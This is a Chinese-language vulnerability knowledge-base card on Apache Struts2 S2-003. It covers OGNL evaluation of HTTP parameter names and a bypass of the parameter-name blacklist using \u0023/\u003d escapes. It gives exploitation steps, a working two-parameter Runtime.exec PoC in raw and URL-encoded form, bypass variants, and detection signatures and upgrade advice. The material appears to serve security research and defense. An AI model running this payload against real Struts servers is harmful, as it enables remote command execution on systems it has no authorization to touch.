---
id: web-java-framework-struts2-s2-003-unicode-hash-param-name-ognl-rce
title: Struts2 S2-003：HTTP 参数名被当作 OGNL 表达式求值，\u0023/\u003d 编码绕过 ParameterInterceptor 黑名单执行命令
type: scenario
domain: web
path: web/java/framework/struts2
technique: struts2-param-name-ognl-unicode-blacklist-bypass
tags:
- java
- struts2
- ognl
- expression-injection
- rce
- blacklist-bypass
- unicode-escape
cve: []
severity: critical
confidence: high
affected_versions: Struts 2.0.0 - 2.1.8.1
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1003
  verified_at: '2026-11-22T02:06:18+08:00'
  notes: 已对照原文全文与11张配图核对；原理（参数名OGNL求值、acceptableName黑名单、JavaCharStream在黑名单检查之后解码\uXXXX）、触发条件、双参数PoC、影响版本Struts 2.0.0-2.1.8.1均与原文一致；原文未给CVE故cve为空；标题沿用原文的ParameterInterceptor写法，正文ParametersInterceptor类名正确；未实际执行PoC
url: /docs/web/java/framework/struts2/web-java-framework-struts2-s2-003-unicode-hash-param-name-ognl-rce/
draft: false
kb_aliases:
- S2-003
- Struts2 参数名 OGNL 注入
- ParameterInterceptor acceptableName 绕过
- '\u0023 绕过 # 黑名单'
- OGNL JavaCharStream unicode 解码
- xwork.MethodAccessor.denyMethodExecution
- Struts2 2.0.8 RCE
---

## 一句话结论

Struts2 的 `ParametersInterceptor` 会把每个 HTTP 参数**名**当作 OGNL 表达式交给 `OgnlValueStack.setValue(name, value)` 求值；它用 `acceptableName()` 黑名单拦住 `#`、`=` 等字符，但 OGNL 的 `compile()` 在检查之后才由 `JavaCharStream.readChar()` 解码 `\uXXXX`，所以把 `#`、`=` 写成 `\u0023`、`\u003d` 即可穿过黑名单，配合先关闭 `denyMethodExecution` 再调用 `Runtime.exec` 完成 RCE。

## 原理

1. `ParametersInterceptor.doIntercept()` 在处理请求参数前调用 `OgnlContextState.setDenyMethodExecution(contextMap, true)`，然后 `setParameters(action, stack, parameters)`；
2. `setParameters()` 遍历参数表，对参数名 `name` 先做 `acceptableName(name)` 校验。xwork 2.0.3 的实现里非法字符包括 `=`、`,`、`#`、`:`（另有 `isExcluded(name)` 正则，默认 `dojo\..*`）；
3. 通过校验后执行 `stack.setValue(name, value)`：`OgnlValueStack.setValue → OgnlUtil.setValue → Ognl.setValue(compile(name), context, root, value)`；
4. `compile()` 内部 `Ognl.parseExpression(expression)`，表达式先在 `JavaCharStream.readChar()` 中做 `\uXXXX` 解码再交给语法分析器——**解码发生在黑名单检查之后**，因此 `\u0023`（解码后为 `#`）和 `\u003d`（解码后为 `=`）能进入最终 AST；
5. 解析出的表达式由 `Ognl.setValue()` 真正执行。由于拦截器已把 `denyMethodExecution` 置 true，payload 必须先用 `#context['xwork.MethodAccessor.denyMethodExecution']=false` 改写上下文开关，随后 `@java.lang.Runtime@getRuntime().exec(...)` 才能执行；
6. 参数名里不能出现逗号，无法用 OGNL 逗号表达式串联多条语句，payload 用 `('expr1')(bla)(bla)` 的括号链（OGNL ASTEval，依次求值每个子表达式），`(bla)` 只是占位属性访问。

## 触发条件

- Struts 2.0.0 – 2.1.8.1（本卡按原文影响区间；分析环境为 Tomcat 6.0.10 + struts-2.0.8）；
- 存在一个会被 `ParametersInterceptor` 处理参数的 Action 请求（任意带参数的 `.action` 请求即可），参数名可控；
- 该版本尚无 `allowStaticMethodAccess`/`SecurityMemberAccess` 等后续沙箱（S2-003 原始缺口阶段，只需关掉 `denyMethodExecution`）。

## 利用步骤

1. 找任意接受参数的 Action 入口（如 `login.action`）；
2. 第一个参数名置 `#context['xwork.MethodAccessor.denyMethodExecution']=false`，关闭方法执行限制（`#`→`\u0023`，`=`→`\u003d`）；
3. 第二个参数名放入执行表达式的赋值 `#myret=@java.lang.Runtime@getRuntime().exec('...')`，同样处理特殊字符；
4. 两个参数名都用 `('...')(bla)(bla)` 包起来——括号链让参数名成为一个合法的 OGNL ASTEval 表达式，`bla` 是不存在的属性，只作占位；
5. 请求发出后命令即执行；无回显时用时间盲测或外带确认。

## PoC

原文弹计算器的最小 payload（GET 参数名即表达式，值任意）：

```http
GET /struts2_003/login.action?('\u0023context[\'xwork.MethodAccessor.denyMethodExecution\']\u003dfalse')(bla)(bla)&('\u0023myret\u003d@java.lang.Runtime@getRuntime().exec(\'deepin-calculator\')')(bla)(bla) HTTP/1.1
```

URL 编码后等价形态（浏览器/代理自动编码）：

```text
login.action?%28%27%5Cu0023context%5B%5C%27xwork.MethodAccessor.denyMethodExecution%5C%27%5D%5Cu003dfalse%27%29%28bla%29%28bla%29&%28%27%5Cu0023myret%5Cu003d%40java.lang.Runtime%40getRuntime%28%29.exec%28%5C%27deepin-calculator%5C%27%29%27%29%28bla%29%28bla%29
```

## 变体与关联

- 编码变体：黑名单里其它字符同理可用 `\uXXXX` 绕过，如 `=`→`\u003d`；也可用十六进制/八进制等 OGNL 认可的字面量写法；
- 语句串联变体：逗号被拦，改用 `(...)(...)` 括号链或 `+` 拼接、`#var=` 赋值逐段执行；
- 上下文开关：本阶段只需 `denyMethodExecution=false`；后续版本加入 `allowStaticMethodAccess` 与 `SecurityMemberAccess` 后，需要进一步改写 `#_memberAccess`（见 [[web-java-framework-struts2-s2-005-memberaccess-allowstatic-bypass]]，即 S2-005 对本补丁的绕过）；
- 关联：[[web-java-framework-struts2-s2-001-form-repopulate-ognl-rce]]（同为 2.0.x 时代 OGNL 求值，但入口是表单回填）、[[web-java-framework-struts2-s2-016-legacy-version-ognl-rce]]（redirect 前缀参数进入 OGNL）。

## 检测与防御

- 升级：Struts ≥ 2.2.1（或至少应用 S2-003/S2-005 的补丁版本），并同步升级 xwork；
- 参数名白名单：S2-005 之后的官方修复即用严格白名单正则 `[a-zA-Z0-9\.\]\[\(\)_\'\s]+` 校验参数名，可作自定义过滤器参考；
- 检测：请求参数名中出现 `#`、`%5Cu0023`、`(`、`)`、`@java.lang.Runtime@`、`getRuntime`、`ProcessBuilder`、`xwork.MethodAccessor.denyMethodExecution`、`#_memberAccess` 等特征；参数名含 OGNL 语法本身即异常；
- 运行层：以最小权限运行容器，禁止 Web 进程创建子进程；WAF 规则仅作补充。
